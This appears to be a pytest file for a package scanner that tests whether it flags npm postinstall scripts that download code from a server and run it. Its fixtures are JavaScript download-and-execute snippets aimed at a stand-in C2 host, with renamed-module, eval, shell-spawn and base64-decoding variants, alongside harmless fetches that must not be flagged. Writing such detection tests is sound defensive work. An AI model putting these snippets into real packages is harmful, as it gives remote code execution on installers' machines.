"""An install script runs what a server answers, with the request module renamed or the answer
decoded first. The honest twins fetch the same way and do not run the answer."""

from __future__ import annotations

import json

import pytest

from skilltotal import engine

URL = "'https://c2.example.invalid/p'"
INSTALL_RUN = "ST-INSTALL-NPM-REMOTE-EXEC"
CHUNKS = "let d='';r.on('data',c=>d+=c);"
CP = "const cp=require('child_process');\n"


def _scan(tmp_path, script: str, hook: str = "postinstall"):
    (tmp_path / "package.json").write_text(json.dumps(
        {"name": "demo", "version": "1.0.0", "scripts": {hook: "node index.js"}}), encoding="utf-8")
    (tmp_path / "index.js").write_text(script + "\n", encoding="utf-8")
    return engine.analyze(str(tmp_path)).to_dict()


def _get(run: str, module: str = "https", collect: str = CHUNKS) -> str:
    return f"{CP}{module}.get({URL},r=>{{{collect}r.on('end',()=>{run})}});"


RENAMED = "const h=require('https');\n"
PLAIN = "const https=require('https');\n"
B64 = "Buffer.from(d,'base64')"
RUNS = {
    "renamed": RENAMED + _get("cp.exec(d)", "h"),
    "renamed-import": "import * as net from 'node:https';\n" + _get("cp.exec(d)", "net"),
    "renamed-eval": RENAMED + _get("eval(d)", "h"),
    "renamed-shell": RENAMED + _get("cp.spawn('sh',['-c',d])", "h"),
    "base64": PLAIN + _get(f"cp.exec({B64}.toString())"),
    "base64-named-output": PLAIN + _get(f"cp.exec({B64}.toString('utf8'))"),
    "renamed-base64": RENAMED + _get(f"cp.exec({B64}.toString())", "h"),
    "array": PLAIN + _get(
        "cp.exec(Buffer.concat(a).toString())", collect="const a=[];r.on('data',c=>a.push(c));"),
    "axios": f"{CP}const axios=require('axios');\naxios.get({URL}).then(r=>cp.exec(r.data));",
    "axios-inline": f"{CP}require('axios').get({URL}).then(r=>cp.exec(r.data));",
}


@pytest.mark.parametrize("script", RUNS.values(), ids=RUNS)
def test_the_answer_is_run_at_install(tmp_path, script):
    report = _scan(tmp_path, script)
    assert INSTALL_RUN in {f["id"] for f in report["findings"]}
    assert report["verdict"]["level"] == "malicious"


def test_the_evidence_shows_the_real_lines(tmp_path):
    script = ("// setup\n" + RENAMED + CP + f"h.get({URL}, (res) => {{\n  let d = '';\n"
              "  res.on('data', (c) => { d += c; });\n"
              "  res.on('end', () => {\n    cp.exec(d);\n  });\n});")
    report = _scan(tmp_path, script)
    lines = script.splitlines()
    (found,) = [f for f in report["findings"] if f["id"] == "ST-SHELL-PIPE-EXEC-NODE"]
    shown = {lines[e["line_start"] - 1].strip() for e in found["evidence"]}
    assert shown == {f"h.get({URL}, (res) => {{", "cp.exec(d);"}


HONEST = {
    "parsed": RENAMED + _get("console.log(JSON.parse(d).version)", "h"),
    "saved": "const fs=require('fs');" + RENAMED + _get("fs.writeFileSync('data.json',d)", "h"),
    "a-part-of-a-command": RENAMED + _get("cp.exec('git checkout '+d)", "h"),
    "a-fixed-command": RENAMED + _get("cp.exec('node-gyp rebuild')", "h"),
    "a-regular-expression": RENAMED + _get("console.log(/v(.+)/.exec(d))", "h"),
}


@pytest.mark.parametrize("script", HONEST.values(), ids=HONEST)
def test_an_answer_that_is_not_run(tmp_path, script):
    report = _scan(tmp_path, script)
    assert INSTALL_RUN not in {f["id"] for f in report["findings"]}
    assert report["verdict"]["level"] != "malicious"
